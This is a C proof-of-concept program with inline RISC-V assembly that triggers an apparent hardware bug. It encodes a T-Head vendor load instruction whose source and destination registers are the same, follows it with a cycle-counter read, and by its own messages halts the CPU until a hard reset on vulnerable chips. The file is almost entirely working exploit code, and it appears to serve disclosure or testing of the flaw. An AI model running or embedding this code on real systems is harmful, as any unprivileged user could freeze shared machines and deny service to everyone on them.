#include <stdio.h>

int main() {
    printf("WARNING: Are you sure that you want to halt the CPU? The machine requires a hard reset afterwards. Press ENTER to continue.\n");
    getchar();

    printf("Running the PoC... On vulnerable machines this should be the last thing you see. On non-vulnerable machines this will SIGILL.\n");
    fflush(stdout);

    asm volatile(
        // Load any valid address into a chosen register.
        "lla t0, main\n"

        // Execute any of
        // th.lbib, th.ldia, th.lbia, th.lwuia, th.lbuia, th.lbuib, th.ldib, th.lhuib, th.lwuib, th.lwib, th.lhuia, th.lhia, th.lwia, th.lhib
        // with result and source registers the same as above.
        //
        // th.lbib t0, (t0), 0, 0
        //         rd,  rs1
        // if (rs1 != rd) {
        //     rs1 := rs1 + (sign_extend(imm5) << imm2)
        //     rd := sign_extend(mem[rs1])
        // }
        ".fill 1, 4, 0x802c28b\n"

        // Do a CSR read on the chosen register.
        "rdcycle t0\n"

        // And use the chosen register in some way.
        "li t0, 0\n"
        /* "ld t0, 0(t0)\n" */
        /* "sd t0, 0(t0)\n" */

        // Make sure that we just crash here with SIGILL if the lock doesnt work.
        // Otherwise the libc would probably accidentally trigger the crash.
        ".fill 1, 4, 0"
    );
}
